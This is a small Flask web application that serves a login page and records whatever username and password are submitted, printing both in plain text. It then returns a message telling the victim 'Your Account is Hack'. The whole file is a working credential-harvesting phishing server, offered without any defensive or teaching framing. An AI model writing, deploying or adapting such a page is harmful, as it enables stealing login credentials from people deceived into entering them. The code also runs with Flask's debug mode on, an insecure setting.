from flask import Flask, render_template, request

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('login.html')

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    password = request.form['password']

    print("Username:", username)
    print("Password:", password)

    return "☠️ ThankYou Your Account is Hack ☠️"

app.run(debug=True)